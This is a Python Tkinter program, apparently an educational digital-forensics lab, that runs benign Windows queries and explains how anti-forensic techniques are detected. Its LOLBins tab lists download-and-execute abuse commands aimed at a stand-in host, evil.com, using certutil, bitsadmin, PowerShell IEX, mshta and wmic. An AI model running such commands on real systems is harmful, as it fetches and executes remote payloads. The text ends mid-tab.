import tkinter as tk
from tkinter import ttk, scrolledtext
import subprocess
import base64
import os
import time
import shutil
from datetime import datetime
import psutil
from pathlib import Path


class AntiForensicDemonstration:
    def __init__(self, root):
        self.root = root
        self.root.title("Anti-Forensic Concepts Lab - Educational Demonstration")
        self.root.geometry("1200x750")
        self.root.configure(bg="#f0f0f0")

        main_frame = ttk.Frame(root)
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)

        title_label = ttk.Label(
            main_frame,
            text="Anti-Forensic Concepts Lab - Educational DFIR Demonstration",
            font=("Arial", 14, "bold"),
        )
        title_label.pack(pady=10)

        self.notebook = ttk.Notebook(main_frame)
        self.notebook.pack(fill=tk.BOTH, expand=True)

        self.create_tabs()

    def create_tabs(self):
        techniques = [
            ("Log Gap Analysis", self.create_log_gap_tab),
            ("Timestamp Inconsistency", self.create_timestamp_tab),
            ("Base64 Obfuscation", self.create_base64_tab),
            ("LOLBins Usage", self.create_lolbins_tab),
            ("Memory vs Disk", self.create_memory_tab),
            ("Steganography", self.create_steganography_tab),
            ("Process Tree Analysis", self.create_process_tree_tab),
            ("Artifact Reduction", self.create_artifact_reduction_tab),
            ("Cross-Artifact Correlation", self.create_cross_artifact_tab),
            ("System Cleanliness Analysis", self.create_clean_system_tab),
        ]

        for title, creator_func in techniques:
            frame = ttk.Frame(self.notebook)
            self.notebook.add(frame, text=title)
            creator_func(frame)

    def create_output_widgets(self, parent):
        """Create per-tab widgets and return them directly (no shared state)."""
        instructions_frame = ttk.LabelFrame(parent, text="Instructions & Concept")
        instructions_frame.pack(fill=tk.X, padx=10, pady=5)

        instructions_text = scrolledtext.ScrolledText(
            instructions_frame,
            height=4,
            wrap=tk.WORD,
            font=("Segoe UI", 11),
            bg="#f7fbff",
            fg="#123049",
            insertbackground="#123049",
        )
        instructions_text.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)

        output_frame = ttk.LabelFrame(parent, text="Demonstration Output & Analysis")
        output_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=5)

        output_text = scrolledtext.ScrolledText(
            output_frame,
            height=22,
            wrap=tk.WORD,
            font=("Consolas", 12),
            bg="#0f172a",
            fg="#e2e8f0",
            insertbackground="#f8fafc",
            selectbackground="#1d4ed8",
            selectforeground="#eff6ff",
        )
        output_text.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)

        # Styled tags for readable, colorful forensic output.
        output_text.tag_configure("default", foreground="#e2e8f0", font=("Consolas", 12))
        output_text.tag_configure("header", foreground="#facc15", font=("Consolas", 13, "bold"))
        output_text.tag_configure("subheader", foreground="#93c5fd", font=("Consolas", 12, "bold"))
        output_text.tag_configure("separator", foreground="#38bdf8", font=("Consolas", 12, "bold"))
        output_text.tag_configure("info", foreground="#cbd5e1", font=("Consolas", 12))
        output_text.tag_configure("success", foreground="#86efac", font=("Consolas", 12, "bold"))
        output_text.tag_configure("warning", foreground="#fbbf24", font=("Consolas", 12, "bold"))
        output_text.tag_configure("error", foreground="#f87171", font=("Consolas", 12, "bold"))
        output_text.tag_configure("stderr", foreground="#fb7185", font=("Consolas", 12, "bold"))
        output_text.tag_configure("label", foreground="#c4b5fd", font=("Consolas", 12, "bold"))
        output_text.tag_configure("cmd_label", foreground="#f59e0b", font=("Consolas", 12, "bold"))
        output_text.tag_configure("cmd", foreground="#22d3ee", font=("Consolas", 12, "bold"))
        output_text.tag_configure("path", foreground="#34d399", font=("Consolas", 12, "bold"))

        button_frame = ttk.Frame(parent)
        button_frame.pack(fill=tk.X, padx=10, pady=5)

        return instructions_text, output_text, button_frame

    def _make_helpers(self, output_text):
        """Return clear/add/run_cmd helpers closed over a specific output widget."""
        def clear():
            output_text.delete(1.0, tk.END)

        def _guess_tag(text):
            s = str(text)
            if s.startswith("="):
                return "separator"
            if "DEMONSTRATION" in s or "VERDICT" in s:
                return "header"
            if s.startswith("[ERROR"):
                return "error"
            if s.startswith("[STDERR"):
                return "stderr"
            if s.startswith("[TIMEOUT"):
                return "warning"
            if s.startswith("[!"):
                return "warning"
            if s.startswith("[+") or s.startswith("✓"):
                return "success"
            if s.startswith("[*") or s.startswith("[CMD]"):
                return "subheader"
            return "default"

        def add(text="", tag=None):
            use_tag = tag or _guess_tag(text)
            output_text.insert(tk.END, str(text) + "\n", use_tag)
            output_text.see(tk.END)
            self.root.update()

        def add_parts(parts):
            for text, tag in parts:
                output_text.insert(tk.END, str(text), tag)
            output_text.insert(tk.END, "\n")
            output_text.see(tk.END)
            self.root.update()

        def run_cmd(cmd_list, label="", cwd=None, timeout=15):
            display_cwd = cwd or os.getcwd()
            add("")
            add_parts([("[CMD] ", "cmd_label"), (label or "Command Execution", "subheader")])
            add_parts([("      Command : ", "label"), (" ".join(cmd_list), "cmd")])
            add_parts([("      Location: ", "label"), (display_cwd, "path")])
            add("-" * 60, "separator")

            effective_cmd = list(cmd_list)
            # PowerShell can emit progress as CLIXML on stderr in non-console hosts.
            # Suppress progress serialization so GUI output only shows meaningful data.
            if effective_cmd and effective_cmd[0].lower() in ("powershell", "pwsh"):
                if "-NoLogo" not in effective_cmd:
                    effective_cmd.insert(1, "-NoLogo")
                if "-NonInteractive" not in effective_cmd:
                    effective_cmd.insert(1, "-NonInteractive")
                if "-Command" in effective_cmd:
                    cmd_idx = effective_cmd.index("-Command")
                    if cmd_idx + 1 < len(effective_cmd):
                        ps_script = effective_cmd[cmd_idx + 1]
                        effective_cmd[cmd_idx + 1] = (
                            "$ProgressPreference='SilentlyContinue'; " + ps_script
                        )

            try:
                result = subprocess.run(
                    effective_cmd, capture_output=True, text=True,
                    timeout=timeout, cwd=cwd
                )
                if result.stdout.strip():
                    add(result.stdout.rstrip(), "info")
                if result.stderr.strip():
                    stderr_text = result.stderr.rstrip()
                    # Ignore known PowerShell CLIXML progress noise.
                    if not ("#< CLIXML" in stderr_text and "<Objs Version=" in stderr_text):
                        add(f"[STDERR] {stderr_text}", "stderr")
                return result
            except subprocess.TimeoutExpired:
                add("[TIMEOUT] Command exceeded time limit.", "warning")
                return None
            except Exception as e:
                add(f"[ERROR running command] {e}", "error")
                return None

        return clear, add, run_cmd

    # TAB 1: LOG GAP ANALYSIS
    def create_log_gap_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Log Gap Analysis: Demonstrates how forensic investigators detect missing or "
            "deleted event logs. Real systems maintain continuous event sequences. Suspicious "
            "gaps indicate tampering. This analysis checks Windows Event Log timestamps for continuity.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("LOG GAP ANALYSIS DEMONSTRATION")
            add("=" * 80)
            add("\n[*] Retrieving the 20 most recent Security Event Log entries...\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-EventLog -LogName Security -Newest 20 | "
                 "Select-Object EventID,TimeGenerated,"
                 "@{Name='Summary';Expression={$_.Message.Substring(0,[math]::Min(60,$_.Message.Length))}} | "
                 "Format-Table -AutoSize"],
                label="Get-EventLog Security (last 20)",
            )
            add("\n[*] Fetching overall event log sizes...\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-EventLog -List | Select-Object Log,"
                 "@{Name='Entries';Expression={$_.Entries.Count}},"
                 "@{Name='MaxSize(KB)';Expression={$_.MaximumKilobytes}} | Format-Table"],
                label="Get-EventLog -List (all logs)",
            )
            add("\n[!] GAP ANALYSIS INTERPRETATION:")
            add("-" * 80)
            add("  Continuous Event IDs : Normal operation")
            add("  Missing Event IDs    : Tampering or log clearing")
            add("  Time jumps >5 min    : Malware or logs disabled")
            add("  Repeated events only : Possible log injection")
            add("\n[*] Investigators also correlate with:")
            add("  - System log timestamps")
            add("  - Registry modification times")
            add("  - File access times (MFT)")

        ttk.Button(btn_frame, text="Run Log Gap Analysis", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 2: TIMESTAMP INCONSISTENCY
    def create_timestamp_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Timestamp Inconsistency: Creation vs Modified date discrepancies indicate "
            "file tampering. This creates, modifies, and copies a temp file while capturing "
            "all timestamp changes, then queries them via the OS dir command.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("TIMESTAMP INCONSISTENCY DEMONSTRATION")
            add("=" * 80)

            temp_dir = Path(os.environ.get("TEMP", "C:\\Temp"))
            test_file = temp_dir / "timestamp_test.txt"
            test_file2 = temp_dir / "timestamp_copy.txt"

            try:
                add(f"\n[*] Working directory: {temp_dir}")
                add(f"[*] Creating: {test_file}")
                test_file.write_text("Original content")
                time.sleep(1)

                stat = os.stat(test_file)
                created = datetime.fromtimestamp(stat.st_ctime)
                modified = datetime.fromtimestamp(stat.st_mtime)
                add(f"\n[+] After creation:")
                add(f"    Created  (st_ctime): {created}")
                add(f"    Modified (st_mtime): {modified}")

                add("\n[*] Modifying content after 1-second pause...")
                time.sleep(1)
                test_file.write_text("Modified content — second write")

                stat2 = os.stat(test_file)
                modified2 = datetime.fromtimestamp(stat2.st_mtime)
                add(f"\n[+] After modification:")
                add(f"    Created  (st_ctime): {created}  (unchanged)")
                add(f"    Modified (st_mtime): {modified2}")
                add(f"    Delta              : {(modified2 - modified).total_seconds():.1f}s")

                add("\n[*] Copying with shutil.copy2 (preserves mtime)...")
                shutil.copy2(test_file, test_file2)
                stat3 = os.stat(test_file2)
                add(f"\n[+] Copy timestamps:")
                add(f"    Created  (st_ctime): {datetime.fromtimestamp(stat3.st_ctime)}")
                add(f"    Modified (st_mtime): {datetime.fromtimestamp(stat3.st_mtime)}")

                run_cmd(
                    ["cmd", "/c", f"dir /T:C {temp_dir}\\timestamp_*.txt"],
                    label="dir /T:C — shows creation time column",
                    cwd=str(temp_dir),
                )
                run_cmd(
                    ["cmd", "/c", f"dir /T:W {temp_dir}\\timestamp_*.txt"],
                    label="dir /T:W — shows last write time column",
                    cwd=str(temp_dir),
                )

                add("\n[!] FORENSIC INDICATORS:")
                add("  Created > Modified        : Impossible — tampering confirmed")
                add("  Many files same timestamp : Suspicious batch operation")
                add("  Timestamps at round seconds: Anti-forensic tool usage")
                add("\n[*] Detection: MFT $STANDARD_INFORMATION vs $FILENAME discrepancy")
            except Exception as e:
                add(f"[ERROR] {e}")
            finally:
                test_file.unlink(missing_ok=True)
                test_file2.unlink(missing_ok=True)

        ttk.Button(btn_frame, text="Demonstrate Timestamps", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 3: BASE64 OBFUSCATION
    def create_base64_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Base64 Obfuscation: NOT encryption — just obfuscation. Common in PowerShell "
            "-EncodedCommand attacks. This encodes a real PowerShell command and executes it "
            "via -EncodedCommand so you can see exactly what the shell receives.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("BASE64 OBFUSCATION DEMONSTRATION")
            add("=" * 80)

            samples = [
                "powershell.exe -Command",
                "C:\\Windows\\System32\\cmd.exe",
                "whoami /all",
                "copy C:\\sensitive C:\\backup",
                "reg query HKLM\\Security",
            ]

            add("\n[*] Python base64 encode/decode round-trip:\n")
            add(f"{'Original':<45} {'Encoded':<55} {'Decoded'}")
            add("-" * 80)
            for s in samples:
                enc = base64.b64encode(s.encode()).decode()
                dec = base64.b64decode(enc).decode()
                add(f"{s:<45} {enc:<55} {dec}")

            ps_cmd = "Get-Process | Select-Object Name,CPU | Sort-Object CPU -Descending | Select-Object -First 5"
            ps_b64 = base64.b64encode(ps_cmd.encode("utf-16-le")).decode()

            add(f"\n[*] PowerShell -EncodedCommand (UTF-16LE encoding)")
            add(f"    Plain   : {ps_cmd}")
            add(f"    Encoded : {ps_b64}")

            run_cmd(
                ["powershell", "-NoProfile", "-EncodedCommand", ps_b64],
                label="powershell -EncodedCommand <base64> — executes encoded payload",
            )

            add("\n[!] FORENSIC DETECTION:")
            add("  - Event 4688 command line shows -EncodedCommand flag")
            add("  - ScriptBlockLogging (Event 4104) logs the DECODED content")
            add("  - Sysmon Event 1 captures full command line + hash")
            add("  - Base64 alphabet [A-Za-z0-9+/=] is regex-detectable in SIEM")
            add("\n  Base64 is NOT encryption — reversed in milliseconds.")

        ttk.Button(btn_frame, text="Show Obfuscation Examples", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 4: LOLBINS
    def create_lolbins_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "LOLBins: Legitimate Windows binaries abused by attackers. This runs real "
            "certutil, wmic, and powershell commands in their legitimate forms so you can "
            "see the exact command and output, then explains how they are abused.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("LOLBINS — LIVING OFF THE LAND BINARIES")
            add("=" * 80)

            notepad = Path(os.environ.get("SYSTEMROOT", "C:\\Windows")) / "System32" / "notepad.exe"

            add("\n[*] 1. CERTUTIL — legitimate hash verification:\n")
            run_cmd(
                ["certutil", "-hashfile", str(notepad), "SHA256"],
                label="certutil -hashfile notepad.exe SHA256",
            )

            add("\n[*] 2. WMIC — OS information query:\n")
            run_cmd(
                ["wmic", "os", "get", "Caption,Version,BuildNumber"],
                label="wmic os get Caption,Version,BuildNumber",
            )

            add("\n[*] 3. PowerShell — process enumeration (reconnaissance):\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-Process | Sort-Object CPU -Descending | "
                 "Select-Object Name,Id,@{N='Mem(MB)';E={[math]::Round($_.WorkingSet/1MB,1)}} | "
                 "Select-Object -First 8 | Format-Table -AutoSize"],
                label="Get-Process — legitimate but commonly used for recon",
            )

            add("\n[!] HOW THESE SAME BINARIES ARE ABUSED:")
            add("-" * 80)
            abuse = [
                ("certutil",   "certutil -urlcache -split -f http://evil.com/bad.exe %TEMP%\\bad.exe"),
                ("bitsadmin",  "bitsadmin /transfer job /download /priority high http://evil.com/bad.exe %TEMP%\\bad.exe"),
                ("powershell", "IEX(New-Object Net.WebClient).DownloadString('http://evil.com/payload')"),
                ("rundll32",   "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \"<script>evil</script>\""),
                ("wmic",       "wmic process call create \"cmd.exe /c powershell -enc <b64payload>\""),
                ("mshta",      "mshta http://evil.com/payload.hta"),
            ]
            for binary, malicious in abuse:
                add(f"\n  Binary   : {binary}")
                add(f"  Malicious: {malicious}")

            add("\n[!] DETECTION:")
            add("  - Event 4688 command line flags unusual arguments")
            add("  - Sysmon Event 3: network connection from certutil/bitsadmin")
            add("  - Parent anomaly: Office.exe spawning certutil")
            add("  - Reference: lolbas-project.github.io")

        ttk.Button(btn_frame, text="Analyze LOLBins", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 5: MEMORY VS DISK
    def create_memory_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Memory vs Disk Artifacts: In-memory execution leaves no file on disk. "
            "This lists running processes via both psutil and tasklist so you can compare "
            "the in-memory view vs OS-level view, and checks disk presence of executables.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("MEMORY VS DISK ARTIFACTS DEMONSTRATION")
            add("=" * 80)

            add("\n[*] OS-level process list (tasklist):\n")
            run_cmd(
                ["tasklist", "/FO", "TABLE", "/NH"],
                label="tasklist /FO TABLE — what the OS sees running",
            )

            add("\n[*] Top 15 processes by memory (psutil):\n")
            add(f"    Script: {__file__}")
            add(f"    psutil: {psutil.__version__}\n")

            procs = []
            for p in psutil.process_iter(["pid", "name", "memory_info"]):
                try:
                    procs.append(p.info)
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    pass
            procs.sort(key=lambda x: x["memory_info"].rss, reverse=True)

            add(f"{'Process':<30} {'PID':<8} {'Mem (MB)':<12} {'Note'}")
            add("-" * 65)
            for p in procs[:15]:
                mb = p["memory_info"].rss / 1024 / 1024
                name = p["name"][:29]
                note = "monitor" if any(k in name.lower() for k in ["powershell", "cmd", "wscript", "mshta"]) else ""
                add(f"{name:<30} {p['pid']:<8} {mb:<12.1f} {note}")

            add("\n[*] Checking disk presence of top 5 process executables:\n")
            for p in procs[:5]:
                try:
                    exe = psutil.Process(p["pid"]).exe()
                    on_disk = Path(exe).exists() if exe else False
                    add(f"  {p['name']:<30} on_disk={on_disk}  path={exe}")
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    pass

            add("\n[!] IN-MEMORY ONLY EXECUTION (no disk trace):")
            add("  - Reflective DLL injection")
            add("  - PowerShell IEX / Invoke-Expression")
            add("  - Process hollowing (legit PID, replaced memory)")
            add("  - .NET Assembly.Load() at runtime")
            add("\n[*] Disk artifacts that survive after process exits:")
            add("  - Prefetch: C:\\Windows\\Prefetch\\*.pf")
            add("  - AmCache.hve / ShimCache registry")
            add("  - $MFT entry + $UsnJrnl change journal")
            add("\n[*] Memory forensic tools: Volatility 3, WinPmem, Rekall")

        ttk.Button(btn_frame, text="Analyze Memory vs Disk", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 6: STEGANOGRAPHY
    def create_steganography_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Steganography: Hides data within carrier files. This creates a real PNG, "
            "performs LSB steganography in Python (embedding and extracting a secret message), "
            "then explains forensic detection methods.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("STEGANOGRAPHY DEMONSTRATION")
            add("=" * 80)

            temp_dir = Path(os.environ.get("TEMP", "C:\\Temp"))
            img_path = temp_dir / "stego_carrier.png"
            stego_path = temp_dir / "stego_output.png"

            try:
                from PIL import Image

                add(f"\n[*] Working directory: {temp_dir}")
                add("[*] Creating 200x200 gradient carrier image (PNG)...")
                img = Image.new("RGB", (200, 200))
                pixels = img.load()
                for y in range(200):
                    for x in range(200):
                        pixels[x, y] = (x % 256, y % 256, (x + y) % 256)
                img.save(img_path, "PNG")
                original_size = img_path.stat().st_size
                add(f"    Saved: {img_path}  ({original_size} bytes)")

                secret = "DFIR LAB SECRET: operation=NIGHTHAWK date=2026-04-15"
                add(f"\n[*] Secret message to hide ({len(secret)} bytes):")
                add(f"    {secret}")

                add("\n[*] Embedding via LSB steganography...")
                add("    Each bit of the message replaces the LSB of one pixel channel.")
                carrier = Image.open(img_path).convert("RGB")
                data_bits = "".join(f"{b:08b}" for b in (secret.encode() + b"\x00\x00\x00"))
                px = list(carrier.getdata())
                idx = 0
                new_px = []
                for r, g, b in px:
                    ch = [r, g, b]
                    for i in range(3):
                        if idx < len(data_bits):
                            ch[i] = (ch[i] & 0xFE) | int(data_bits[idx])
                            idx += 1
                    new_px.append(tuple(ch))
                stego = Image.new("RGB", carrier.size)
                stego.putdata(new_px)
                stego.save(stego_path, "PNG")
                stego_size = stego_path.stat().st_size

                add(f"\n[+] Embedding complete:")
                add(f"    Carrier : {original_size} bytes  ({img_path.name})")
                add(f"    Stego   : {stego_size} bytes  ({stego_path.name})")
                add(f"    Delta   : {stego_size - original_size} bytes")

                add("\n[*] Extracting hidden message from stego image (verification)...")
                loaded = Image.open(stego_path).convert("RGB")
                bits_out = ""
                for r, g, b in loaded.getdata():
                    for ch in (r, g, b):
                        bits_out += str(ch & 1)
                out_bytes = bytearray()
                for i in range(0, len(bits_out), 8):
                    val = int(bits_out[i:i+8], 2)
                    out_bytes.append(val)
                    if out_bytes[-3:] == bytearray(3):
                        break
                extracted = out_bytes[:-3].decode(errors="replace")
                add(f"    Extracted: {extracted}")
                add(f"    Match    : {'YES' if extracted == secret else 'NO'}")

            except ImportError:
                add("[!] Pillow not installed — run: pip install pillow")
                add("\n[*] LSB Steganography theory:")
                add("  - Replace LSB of each pixel channel with 1 bit of secret data")
                add("  - 200x200 RGB image can hide: 200*200*3/8 = 15,000 bytes")
                add("  - Visually indistinguishable from original")
                add("\n  Steghide CLI:")
                add("    steghide embed -cf image.jpg -ef secret.txt -p password")
                add("    steghide extract -sf image.jpg -p password")
            except Exception as e:
                add(f"[ERROR] {e}")
            finally:
                img_path.unlink(missing_ok=True)
                stego_path.unlink(missing_ok=True)

            add("\n[!] FORENSIC DETECTION:")
            add("  - Chi-square test: LSB embedding creates flat histogram")
            add("  - RS analysis: pixel pair analysis detects embedding rate")
            add("  - File size anomaly vs resolution")
            add("  - Tools: zsteg, StegDetect, StegExpose, binwalk, exiftool")

        ttk.Button(btn_frame, text="Demonstrate Steganography", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 7: PROCESS TREE ANALYSIS
    def create_process_tree_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Process Tree Analysis: Parent-child relationships expose anomalous spawning. "
            "This queries WMIC for raw PID/PPID data, then builds a condensed tree using "
            "psutil so you can see both the command used and the interpreted result.",
        )

        def demonstrate():
            try:
                clear()
                add("=" * 80)
                add("PROCESS TREE ANALYSIS DEMONSTRATION")
                add("=" * 80)

                add("\n[*] Raw process PID / Parent PID data (first 80 entries):\n")
                run_cmd(
                    [
                        "powershell", "-NoProfile", "-Command",
                        "Get-CimInstance Win32_Process | "
                        "Select-Object -First 80 Name,ProcessId,ParentProcessId | Format-Table -AutoSize"
                    ],
                    label="Get-CimInstance Win32_Process (first 80)",
                )

                add("\n[*] Condensed process tree (psutil):\n")
                add(f"    Script : {__file__}")
                add(f"    psutil : {psutil.__version__}")
                add(f"    Time   : {datetime.now()}\n")

                MONITOR = {"powershell", "cmd", "wscript", "mshta", "rundll32", "cscript", "regsvr32"}
                tree = {}
                for p in psutil.process_iter(["pid", "name", "ppid"]):
                    try:
                        i = p.info
                        name = i.get("name") or "<unknown>"
                        tree[i["pid"]] = {"name": name, "ppid": i["ppid"], "children": []}
                    except (psutil.NoSuchProcess, psutil.AccessDenied):
                        pass
                for pid, info in tree.items():
                    if info["ppid"] in tree:
                        tree[info["ppid"]]["children"].append(pid)

                # Iterative traversal with limits prevents recursion crashes on odd process graphs.
                max_lines = 220
                lines_printed = 0
                seen = set()
                roots = [pid for pid, info in tree.items()
                         if info["ppid"] == 0 or info["ppid"] not in tree]
                for r in sorted(roots)[:12]:
                    stack = [(r, 0)]
                    while stack and lines_printed < max_lines:
                        pid, indent = stack.pop()
                        if pid not in tree:
                            continue
                        key = (pid, indent)
                        if key in seen:
                            continue
                        seen.add(key)

                        info = tree[pid]
                        name_text = info["name"]
                        risky = any(k in name_text.lower() for k in MONITOR)
                        marker = "[!]" if risky else "   "
                        add(f"{'  ' * indent}+-- {marker} {name_text}  (PID {pid})")
                        lines_printed += 1

                        children = sorted(info["children"], reverse=True)
                        for child in children:
                            if child != pid:
                                stack.append((child, indent + 1))

                if lines_printed >= max_lines:
                    add("[!] Output truncated to 220 lines for GUI stability.", "warning")

            except Exception as e:
                add(f"[ERROR] {e}")

            add("\n[!] = process worth examining in an investigation\n")
            add("[!] SUSPICIOUS PARENT-CHILD PATTERNS:")
            rows = [
                ("winword / excel", "cmd / powershell", "CRITICAL — macro exploitation"),
                ("notepad.exe",     "cmd.exe",          "HIGH — code injection"),
                ("svchost.exe",     "cmd.exe",          "HIGH — service abuse"),
                ("System (PID 4)", "powershell.exe",   "HIGH — kernel-level spawn"),
                ("winlogon.exe",   "powershell.exe",   "CRITICAL — persistence"),
            ]
            add(f"{'Parent':<25} {'Child':<20} {'Assessment'}")
            add("-" * 75)
            for p, c, r in rows:
                add(f"{p:<25} {c:<20} {r}")
            add("\n[*] Tools: Process Explorer, Sysmon Event 1, Event 4688, Volatility pstree")

        ttk.Button(btn_frame, text="Build Process Tree", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 8: ARTIFACT REDUCTION
    def create_artifact_reduction_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Artifact Reduction: Portable apps leave fewer traces than installed software. "
            "This queries the live registry to count and list installed software keys, "
            "startup entries, and compares what portable execution would and would not leave.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("ARTIFACT REDUCTION SIMULATION")
            add("=" * 80)

            add("\n[*] Installed software in HKLM Uninstall (installed app artifacts):\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* "
                 "| Select-Object DisplayName,DisplayVersion,Publisher "
                 "| Where-Object {$_.DisplayName} | Sort-Object DisplayName "
                 "| Select-Object -First 20 | Format-Table -AutoSize"],
                label="HKLM Uninstall registry key — artifacts left by installed software",
            )

            add("\n[*] HKCU Run keys (startup persistence entries):\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' "
                 "-ErrorAction SilentlyContinue | Select-Object * -ExcludeProperty PS* | Format-List"],
                label="HKCU Run keys — apps that added startup registry persistence",
            )

            add("\n[*] HKCU\\Software sub-key count (total app footprint):\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "(Get-ChildItem 'HKCU:\\Software' -ErrorAction SilentlyContinue).Count"],
                label="HKCU\\Software count — each installed app typically adds 1-50 keys",
            )

            add("\n[!] INSTALLED vs PORTABLE ARTIFACT COMPARISON:")
            add("-" * 80)
            rows = [
                ("Artifact",             "Installed",               "Portable"),
                ("-" * 22,              "-" * 28,                  "-" * 28),
                ("HKLM Uninstall key",  "YES",                     "NO"),
                ("HKCU\\Software keys", "YES (settings)",          "NO (stored in folder)"),
                ("Start Menu shortcut", "YES",                     "NO"),
                ("Program Files entry", "YES",                     "NO"),
                ("Services / Drivers",  "Possible",                "NO"),
                ("Event 4688",          "YES (installer + app)",   "YES (app only)"),
                ("Prefetch .pf file",   "YES",                     "YES (still executes)"),
                ("MFT / $UsnJrnl",      "YES",                     "YES (files still exist)"),
                ("AmCache.hve",         "YES",                     "YES (binary executed)"),
            ]
            for r in rows:
                add(f"  {r[0]:<25} {r[1]:<30} {r[2]}")

            add("\n[!] What portable apps CANNOT avoid:")
            add("  - Prefetch entry created on first run")
            add("  - MFT record for every file it touches")
            add("  - AmCache / ShimCache binary metadata")
            add("  - $UsnJrnl records every file operation")
            add("  - Event 4688 (if audit policy enabled)")
            add("  - Network: DHCP, DNS, proxy logs external to endpoint")
            add("\n  Reduced footprint != invisible. Absence is detectable.")

        ttk.Button(btn_frame, text="Analyze Artifact Reduction", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 9: CROSS-ARTIFACT CORRELATION
    def create_cross_artifact_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Cross-Artifact Correlation: Multiple independent artifacts confirming the same "
            "activity is powerful evidence. This queries recent files, prefetch, Run MRU, and "
            "event logs simultaneously to show real cross-source correlation.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("CROSS-ARTIFACT CORRELATION DEMONSTRATION")
            add("=" * 80)

            add("\n[*] SOURCE 1 — Shell Recent files:\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-ChildItem ([Environment]::GetFolderPath('Recent')) "
                 "| Sort-Object LastWriteTime -Descending | Select-Object -First 10 Name,LastWriteTime "
                 "| Format-Table -AutoSize"],
                label="Shell:Recent — recently opened files",
            )

            add("\n[*] SOURCE 2 — Prefetch execution history:\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-ChildItem C:\\Windows\\Prefetch\\*.pf "
                 "| Sort-Object LastWriteTime -Descending | Select-Object -First 12 Name,LastWriteTime "
                 "| Format-Table -AutoSize"],
                label="Prefetch *.pf — every program execution leaves a .pf file",
            )

            add("\n[*] SOURCE 3 — Run dialog MRU (typed commands):\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU' "
                 "-ErrorAction SilentlyContinue | Select-Object * -ExcludeProperty PS* | Format-List"],
                label="RunMRU registry key — commands typed into Win+R",
            )

            add("\n[*] SOURCE 4 — Recent Security events:\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "Get-EventLog -LogName Security -Newest 5 "
                 "| Select-Object EventID,TimeGenerated,"
                 "@{N='Msg';E={$_.Message.Substring(0,[math]::Min(70,$_.Message.Length))}} "
                 "| Format-Table -AutoSize"],
                label="Get-EventLog Security (last 5) — OS activity record",
            )

            add("\n[!] CORRELATION STRENGTH:")
            add("-" * 80)
            add("  1 artifact  : Weak  (stale / faked / coincidental)")
            add("  2 corroborating: Medium")
            add("  4+ sources  : STRONG — very hard to tamper all simultaneously")
